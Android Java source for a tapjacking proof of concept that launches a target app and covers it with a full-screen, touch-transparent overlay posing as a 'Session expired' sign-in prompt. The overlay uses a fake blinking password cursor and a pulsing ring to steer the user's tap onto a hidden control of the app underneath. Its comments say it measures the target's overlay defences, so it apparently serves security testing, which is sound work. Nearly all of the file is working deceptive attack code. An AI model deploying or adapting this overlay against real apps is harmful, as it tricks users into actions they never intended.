package dev.tapkit;

import android.animation.ObjectAnimator;
import android.animation.ValueAnimator;
import android.app.Activity;
import android.content.SharedPreferences;
import android.graphics.Canvas;
import android.graphics.Color;
import android.graphics.Paint;
import android.graphics.PixelFormat;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.view.animation.AccelerateDecelerateInterpolator;
import android.view.animation.DecelerateInterpolator;
import android.widget.Button;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.TextView;

/**
 * Sobreposicao sobre o alvo (tapjacking).
 *
 * A camada e' uma tela escura de tela cheia que se apresenta como "sessao
 * expirada" do proprio aplicativo. E' a isca: o usuario toca onde a camada
 * mostra e o toque atravessa para o alvo, porque a janela e' criada com
 * FLAG_NOT_TOUCHABLE.
 *
 * Animacoes: a tela escurece, o cartao sobe, o campo de senha recebe foco falso
 * com cursor piscando, uma barra de progresso corre e um anel pulsa sobre o
 * botao, marcando onde tocar.
 *
 * Defesas que o teste mede no alvo:
 *  - HIDE_OVERLAY_WINDOWS / setHideOverlayWindows(true): a camada nao aparece;
 *  - setFilterTouchesWhenObscured(true): o alvo descarta o toque obscurado.
 */
public class OverlayActivity extends Activity {

    private static final String TAG = "POC-OVERLAY";

    private WindowManager wm;
    private View camada;
    private TouchRipple anel;

    // Referencia de classe: se o app for morto sem passar por onDestroy, a
    // janela da execucao anterior continua na tela. Uma instancia nova usa
    // esta referencia para derruba-la antes de criar a sua.
    private static OverlayActivity anterior;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        // Uma execucao anterior pode ter deixado a camada na tela (o app foi
        // morto sem passar por onDestroy). Duas janelas empilhadas lavam a
        // imagem e parecem uma sobreposicao mais fraca do que ela e'.
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        if (anterior != null && anterior != this) {
            anterior.removerCamada();
        }
        anterior = this;

        SharedPreferences p = getSharedPreferences(ManagerActivity.PREFS, MODE_PRIVATE);
        final String pkg = p.getString(ManagerActivity.K_ALVO_PKG, "");

        android.widget.ScrollView scroll = new android.widget.ScrollView(this);
        scroll.setBackground(Ui.screenBg());
        scroll.setFillViewport(true);

        LinearLayout raiz = Ui.column(this);
        int pad = Ui.dp(this, 18);
        raiz.setPadding(pad, Ui.dp(this, 18), pad, Ui.dp(this, 24));

        raiz.addView(Ui.topBar(this, "Overlay", "Tapjacking layer over the target"));

        LinearLayout card = Ui.card(this, Ui.SURFACE, Ui.STROKE);
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        clp.topMargin = Ui.dp(this, 18);
        raiz.addView(card, clp);

        card.addView(Ui.caption(this, "target"));
        TextView tv = Ui.text(this, pkg == null || pkg.isEmpty() ? "No target selected" : pkg,
                13, Ui.TEXT, true);
        card.addView(tv);

        TextView corpo = Ui.text(this, "The layer presents itself as a session timeout and "
                + "is FLAG_NOT_TOUCHABLE: the tap falls through to the app underneath.",
                13, Ui.TEXT_2, false);
        corpo.setLineSpacing(Ui.dp(this, 2), 1f);
        corpo.setPadding(0, Ui.dp(this, 10), 0, 0);
        card.addView(corpo);

        TextView b1 = Ui.primary(this, "Launch target and apply layer", () -> lancarAlvo(pkg));
        LinearLayout.LayoutParams b1lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        b1lp.topMargin = Ui.dp(this, 20);
        raiz.addView(b1, b1lp);

        TextView b2 = Ui.secondary(this, "Remove layer", this::removerCamada);
        LinearLayout.LayoutParams b2lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        b2lp.topMargin = Ui.dp(this, 10);
        raiz.addView(b2, b2lp);

        scroll.addView(raiz);
        setContentView(scroll);
    }

    private void lancarAlvo(String pkg) {
        android.content.Intent i = getPackageManager().getLaunchIntentForPackage(pkg);
        if (i == null) {
            Log.w(TAG, "no launcher activity for " + pkg);
            return;
        }
        Log.i(TAG, "launching target " + pkg);
        startActivity(i);
        new Handler(Looper.getMainLooper()).postDelayed(this::aplicarCamada, 1300);
    }

    private void aplicarCamada() {
        if (camada != null) {
            return;
        }
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);

        int tipoJanela = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                : WindowManager.LayoutParams.TYPE_PHONE;

        // fundo: escurece a tela inteira
        FrameLayout fundo = new FrameLayout(this);
        // GradientDrawable com cor solida: setBackgroundColor respeita o alpha
        // do tema da janela e o alvo aparece por baixo; o drawable, nao.
        GradientDrawable solido = new GradientDrawable();
        solido.setColor(0xFF0A0D12);
        fundo.setBackground(solido);
        fundo.setClickable(false);
        fundo.setFocusable(false);

        LinearLayout coluna = new LinearLayout(this);
        coluna.setOrientation(LinearLayout.VERTICAL);
        coluna.setGravity(Gravity.CENTER_HORIZONTAL);
        coluna.setPadding(dp(26), 0, dp(26), 0);

        final LinearLayout cartao = new LinearLayout(this);
        cartao.setOrientation(LinearLayout.VERTICAL);
        cartao.setPadding(dp(26), dp(28), dp(26), dp(22));

        GradientDrawable fundoCartao = new GradientDrawable();
        fundoCartao.setColor(0xFF1B212B);
        fundoCartao.setCornerRadius(dp(20));
        fundoCartao.setStroke(dp(1), 0xFF39445A);
        cartao.setBackground(fundoCartao);
        cartao.setElevation(dp(16));

        TextView icone = new TextView(this);
        icone.setText("⚠");
        icone.setTextColor(0xFFE23D3D);
        icone.setTextSize(34);
        icone.setGravity(Gravity.CENTER_HORIZONTAL);
        cartao.addView(icone);

        TextView titulo = new TextView(this);
        titulo.setText("Session expired");
        titulo.setTextColor(Color.WHITE);
        titulo.setTextSize(22);
        titulo.setTypeface(Typeface.DEFAULT_BOLD);
        titulo.setGravity(Gravity.CENTER_HORIZONTAL);
        titulo.setPadding(0, dp(10), 0, dp(6));
        cartao.addView(titulo);

        TextView corpo = new TextView(this);
        corpo.setText("For your security, sign in again to continue.");
        corpo.setTextColor(0xFFB9C2D0);
        corpo.setTextSize(15);
        corpo.setGravity(Gravity.CENTER_HORIZONTAL);
        corpo.setPadding(0, 0, 0, dp(22));
        cartao.addView(corpo);

        final TextView campo = new TextView(this);
        campo.setText("Password");
        campo.setTextColor(0xFF8C97A8);
        campo.setTextSize(16);
        campo.setPadding(dp(16), dp(18), dp(16), dp(18));
        GradientDrawable caixa = new GradientDrawable();
        caixa.setColor(0xFF101620);
        caixa.setCornerRadius(dp(12));
        caixa.setStroke(dp(1), 0xFF4A5568);
        campo.setBackground(caixa);
        cartao.addView(campo, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));

        // cursor piscando: o campo parece estar em foco
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            boolean visivel = true;
            @Override public void run() {
                visivel = !visivel;
                campo.setText(visivel ? "Password|" : "Password");
                new Handler(Looper.getMainLooper()).postDelayed(this, 530);
            }
        });

        TextView acao = new TextView(this);
        acao.setText("SIGN IN");
        acao.setTextColor(Color.WHITE);
        acao.setTextSize(16);
        acao.setTypeface(Typeface.DEFAULT_BOLD);
        acao.setGravity(Gravity.CENTER);
        acao.setPadding(0, dp(18), 0, dp(18));
        GradientDrawable botao = new GradientDrawable();
        botao.setColor(0xFFD93A3A);
        botao.setCornerRadius(dp(12));
        acao.setBackground(botao);
        LinearLayout.LayoutParams lpAcao = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lpAcao.topMargin = dp(18);
        cartao.addView(acao, lpAcao);

        final Progresso barra = new Progresso();
        LinearLayout.LayoutParams lpBarra = new LinearLayout.LayoutParams(dp(140), dp(4));
        lpBarra.topMargin = dp(20);
        lpBarra.gravity = Gravity.CENTER_HORIZONTAL;
        cartao.addView(barra, lpBarra);

        coluna.addView(cartao, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
        fundo.addView(coluna, new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.WRAP_CONTENT,
                Gravity.CENTER));

        WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                tipoJanela,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                        | WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE
                        | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                        | WindowManager.LayoutParams.FLAG_DIM_BEHIND,
                PixelFormat.OPAQUE);
        lp.gravity = Gravity.TOP;
        // FLAG_DIM_BEHIND escurece o que esta atras da janela. Combinado com o
        // fundo solido, o alvo fica apenas insinuado — a camada nao depende do
        // alpha que o sistema atribui a janela de sobreposicao.
        lp.dimAmount = 0.88f;

        camada = fundo;
        fundo.setAlpha(0f);
        cartao.setAlpha(0f);
        cartao.setTranslationY(dp(36));

        try {
            wm.addView(camada, lp);

            ObjectAnimator escurece = ObjectAnimator.ofFloat(fundo, View.ALPHA, 0f, 1f);
            escurece.setDuration(220);
            escurece.start();

            ObjectAnimator sobe = ObjectAnimator.ofFloat(cartao, View.TRANSLATION_Y, dp(36), 0f);
            sobe.setDuration(420);
            sobe.setInterpolator(new DecelerateInterpolator(1.8f));
            sobe.start();

            ObjectAnimator aparece = ObjectAnimator.ofFloat(cartao, View.ALPHA, 0f, 1f);
            aparece.setDuration(320);
            aparece.setStartDelay(80);
            aparece.start();

            barra.iniciar();

            // O anel marca o ponto de toque no botao da isca. A posicao e'
            // lida do proprio botao depois do layout (e depois da animacao de
            // entrada do cartao, que o desloca), para nao depender da altura
            // da tela: um deslocamento fixo em dp so acerta em uma proporcao.
            new Handler(Looper.getMainLooper()).postDelayed(() -> {
                if (camada == null) {
                    return;
                }
                int[] pos = new int[2];
                acao.getLocationOnScreen(pos);
                int lado = dp(180);
                int cx = pos[0] + acao.getWidth() / 2;
                int cy = pos[1] + acao.getHeight() / 2;
                WindowManager.LayoutParams lpr = new WindowManager.LayoutParams(
                        lado, lado, tipoJanela,
                        WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                                | WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE
                                | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                        PixelFormat.TRANSLUCENT);
                lpr.gravity = Gravity.TOP | Gravity.START;
                lpr.x = cx - lado / 2;
                lpr.y = cy - lado / 2;
                try {
                    anel = new TouchRipple();
                    wm.addView(anel, lpr);
                    anel.iniciar();
                } catch (Exception e) {
                    Log.e(TAG, "ring addView failed: " + e);
                    anel = null;
                }
            }, 480);

            Log.i(TAG, "layer applied over " + prefsAlvo());
        } catch (Exception e) {
            Log.e(TAG, "addView failed: " + e);
            camada = null;
        }
    }

    /** Barra de progresso indeterminada, que corre de um lado ao outro. */
    private class Progresso extends View {
        private final Paint p = new Paint(Paint.ANTI_ALIAS_FLAG);
        private float fase = 0f;

        Progresso() {
            super(OverlayActivity.this);
            p.setColor(0xFFD93A3A);
        }

        void iniciar() {
            ValueAnimator a = ValueAnimator.ofFloat(0f, 1f);
            a.setDuration(1600);
            a.setRepeatCount(ValueAnimator.INFINITE);
            a.setInterpolator(new AccelerateDecelerateInterpolator());
            a.addUpdateListener(v -> { fase = (float) v.getAnimatedValue(); invalidate(); });
            a.start();
        }

        @Override
        protected void onDraw(Canvas c) {
            float w = getWidth(), h = getHeight();
            float trilha = w * 0.42f;
            float x = (w + trilha) * fase - trilha;
            c.drawRoundRect(Math.max(0, x), 0, Math.min(w, x + trilha), h, h / 2, h / 2, p);
        }
    }

    /** Anel que pulsa marcando o ponto de toque. */
    private class TouchRipple extends View {
        private final Paint p = new Paint(Paint.ANTI_ALIAS_FLAG);
        private float escala = 0.6f;

        TouchRipple() {
            super(OverlayActivity.this);
            p.setStyle(Paint.Style.STROKE);
            p.setStrokeWidth(dp(4));
            p.setColor(0xDDFFFFFF);
        }

        void iniciar() {
            ValueAnimator a = ValueAnimator.ofFloat(0.55f, 1.0f);
            a.setDuration(900);
            a.setRepeatCount(ValueAnimator.INFINITE);
            a.setRepeatMode(ValueAnimator.REVERSE);
            a.setInterpolator(new AccelerateDecelerateInterpolator());
            a.addUpdateListener(v -> { escala = (float) v.getAnimatedValue(); invalidate(); });
            a.start();
        }

        @Override
        protected void onDraw(Canvas c) {
            float r = Math.min(getWidth(), getHeight()) / 2f * escala;
            c.drawCircle(getWidth() / 2f, getHeight() / 2f, r, p);
        }
    }

    private String prefsAlvo() {
        return getSharedPreferences(ManagerActivity.PREFS, MODE_PRIVATE)
                .getString(ManagerActivity.K_ALVO_PKG, "");
    }

    private void removerCamada() {
        if (camada != null && wm != null) {
            try {
                wm.removeView(camada);
            } catch (Exception ignored) {
            }
            camada = null;
        }
        if (anel != null && wm != null) {
            try {
                wm.removeView(anel);
            } catch (Exception ignored) {
            }
            anel = null;
        }
    }

    @Override
    protected void onDestroy() {
        removerCamada();
        super.onDestroy();
    }

    private int dp(int v) {
        return Math.round(v * getResources().getDisplayMetrics().density);
    }
}
